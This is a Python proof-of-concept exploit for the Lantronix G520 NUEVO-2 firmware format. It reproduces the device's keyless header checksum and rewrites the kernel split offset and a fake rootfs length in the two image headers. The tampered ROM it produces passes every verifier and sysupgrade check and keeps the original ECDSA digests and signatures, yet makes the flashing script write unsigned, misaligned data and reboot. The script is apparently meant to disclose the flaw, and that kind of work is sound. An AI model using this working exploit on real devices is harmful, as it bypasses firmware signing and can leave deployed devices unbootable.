#!/usr/bin/env python3
"""Static PoC for the Lantronix G520 NUEVO-2 "verified bytes != written bytes" issue.

Builds a ROM that passes every check of /bin/is_ltrx_image_valid and of
/sbin/sysupgrade, yet makes /sbin/flash_fw.sh write byte ranges that differ
from the ones covered by the ECDSA signatures.

Only the two 256-byte NUEVO-2 headers are modified and the keyless header
checksums are recomputed.  No signing key is needed; nothing is executed and
no device is touched.

usage: tamper_demo.py <original.rom> <tampered.rom>
"""
import hashlib
import sys

HDR = 256
KROMSZ_OFF = 220            # sbin/sysupgrade:369 / sbin/flash_fw.sh:20  -> hdr0[0xDC]
ROOTFS_LEN_DELTA = 56       # sbin/sysupgrade:397 / sbin/flash_fw.sh:32  -> u32 at kromsz+56
SPARE_OFF = 0x30            # unused bytes inside hdr1, used here to park the fake rootfs length


def be32(b, o):
    return int.from_bytes(b[o:o + 4], 'big')


def put32(b, o, v):
    b[o:o + 4] = v.to_bytes(4, 'big')


def keyless_checksum(h):
    """is_ltrx_image_valid @0x10f04-0x10fa8: 64-bit sum of the big-endian words of the 256-byte
    header (checksum field skipped), carry folded back, result inverted.  No key involved."""
    s = 0
    for i in range(0, HDR, 4):
        if i == 0x10:
            continue
        s += be32(h, i)
        if s > 0xFFFFFFFF:
            s = (s & 0xFFFFFFFF) + 1
    return (~s) & 0xFFFFFFFF


def sha256_at(buf, off, n):
    return hashlib.sha256(memoryview(buf)[off:off + n]).hexdigest()


def verifier_view(buf):
    """Everything _verify_file() looks at: header checks, digest window, signature bytes."""
    pos, idx, segs = 0, 0, []
    while pos < len(buf):
        h = bytes(buf[pos:pos + HDR])
        checks = [
            ("magic 'NUEVO-2'", h[0:7] == b'NUEVO-2'),
            ("version == 1", be32(h, 0x08) == 1),
            ("header length == 256", be32(h, 0x0C) == 256),
            ("mangle type == 0", be32(h, 0x1C) == 0),
            ("keyless checksum", be32(h, 0x10) == keyless_checksum(h)),
            ("product code 'U1'", h[0x28:0x2A] == b'U1'),
            ("signature flag == 1", be32(h, 0x98) == 1),
        ]
        clen = be32(h, 0x38)
        segs.append({'idx': idx, 'pos': pos, 'clen': clen, 'checks': checks,
                     'sig': h[0x9C:0xDC].hex(), 'digest': sha256_at(buf, pos + HDR, clen)})
        pos += HDR + clen
        idx += 1
    return segs


def sysupgrade_view(buf):
    """sbin/sysupgrade:369-413 sanity checks and the resulting flash windows of sbin/flash_fw.sh."""
    size = len(buf)
    kromsz = be32(buf, KROMSZ_OFF)
    rootsz = be32(buf, kromsz + ROOTFS_LEN_DELTA)
    checks = [
        ("kromsz > 0", kromsz > 0),
        ("kromsz < file_size", kromsz < size),
        ("kromsz+56 < file_size", kromsz + 56 < size),
        ("rootsz > 0", rootsz > 0),
        ("rootsz < file_size", rootsz < size),
    ]
    plan = {
        'mtd9 (kernel partition)': (0, kromsz),
        'rootfs UBI volume': (kromsz + HDR, kromsz + HDR + rootsz),
        'env kernel_single_header': (0, HDR),
        'env rootfs_single_header': (kromsz, kromsz + HDR),
    }
    return kromsz, rootsz, checks, plan


def show(title, segs, kromsz, rootsz, checks, plan):
    print(f'--- {title} ---')
    for s in segs:
        print(f"segment {s['idx']} header @0x{s['pos']:X}, content_len hdr[0x38]=0x{s['clen']:X}")
        for name, ok in s['checks']:
            print(f"   verifier check  {name:24s} {'PASS' if ok else 'FAIL'}")
        print(f"   digest window   [0x{s['pos'] + HDR:X}, 0x{s['pos'] + HDR + s['clen']:X})")
        print(f"   sha256          {s['digest'][:32]}...")
        print(f"   signature       {s['sig'][:32]}...")
    print(f'sysupgrade: kromsz=0x{kromsz:X} ({kromsz})  rootsz=0x{rootsz:X} ({rootsz})')
    for name, ok in checks:
        print(f"   sysupgrade check {name:24s} {'PASS' if ok else 'FAIL'}")
    for name, (a, b) in plan.items():
        print(f'   flash_fw.sh writes {name:26s} file[0x{a:X}, 0x{b:X})  ({b - a} bytes)')


def main():
    src, dst = sys.argv[1], sys.argv[2]
    orig = open(src, 'rb').read()
    print(f'original : {src}')
    print(f'           {len(orig)} bytes, sha256 {hashlib.sha256(orig).hexdigest()}')
    segs0 = verifier_view(orig)
    k0, r0, c0, p0 = sysupgrade_view(orig)
    show('ORIGINAL IMAGE', segs0, k0, r0, c0, p0)

    buf = bytearray(orig)
    hdr1 = segs0[1]['pos']
    new_kromsz = k0 - 8
    put32(buf, KROMSZ_OFF, new_kromsz)             # hdr0[0xDC]: split offset used by flash_fw.sh
    put32(buf, hdr1 + SPARE_OFF, 0x200000)         # fake rootfs length, read back from kromsz+56
    put32(buf, 0x10, keyless_checksum(buf[0:HDR]))
    put32(buf, hdr1 + 0x10, keyless_checksum(buf[hdr1:hdr1 + HDR]))
    changed = sum(a != b for a, b in zip(orig, buf))
    print()
    print(f'--- TAMPERING: {changed} of {len(orig)} bytes changed, all inside the two 256-byte headers ---')
    print(f'  hdr0[0xDC] 0x{k0:X} -> 0x{new_kromsz:X}   (file offset {KROMSZ_OFF})')
    print(f'  hdr1[0x30] 0x0 -> 0x200000           (file offset 0x{hdr1 + SPARE_OFF:X})')
    print('  hdr0[0x10], hdr1[0x10] recomputed with the keyless checksum')
    open(dst, 'wb').write(buf)
    print(f'tampered : {dst}')
    print(f'           {len(buf)} bytes, sha256 {hashlib.sha256(buf).hexdigest()}')

    segs1 = verifier_view(buf)
    k1, r1, c1, p1 = sysupgrade_view(buf)
    print()
    show('TAMPERED IMAGE', segs1, k1, r1, c1, p1)

    print()
    print('--- VERDICT ---')
    same = len(segs0) == len(segs1) and all(
        a['digest'] == b['digest'] and a['sig'] == b['sig'] for a, b in zip(segs0, segs1))
    allpass = all(ok for s in segs1 for _, ok in s['checks']) and all(ok for _, ok in c1)
    print(f"all verifier + sysupgrade checks pass on the tampered image : {allpass}")
    print(f"ECDSA inputs (digest, signature) identical to the original : {same}")
    print('=> the ECDSA result for the tampered image equals that of the genuine image (valid).')
    print(f"kernel bytes written to mtd9 : original {p0['mtd9 (kernel partition)'][1] - HDR}, tampered {p1['mtd9 (kernel partition)'][1] - HDR}")
    print(f"rootfs window start          : original 0x{p0['rootfs UBI volume'][0]:X}, tampered 0x{p1['rootfs UBI volume'][0]:X}")
    print(f"rootfs window length         : original 0x{p0['rootfs UBI volume'][1] - p0['rootfs UBI volume'][0]:X}, tampered 0x{p1['rootfs UBI volume'][1] - p1['rootfs UBI volume'][0]:X}")
    print('=> flash_fw.sh installs truncated/misaligned data; mount fails (flash_fw.sh:73),')
    print('   do_stage2:11-18 ignores the exit status and reboots anyway.')


main()
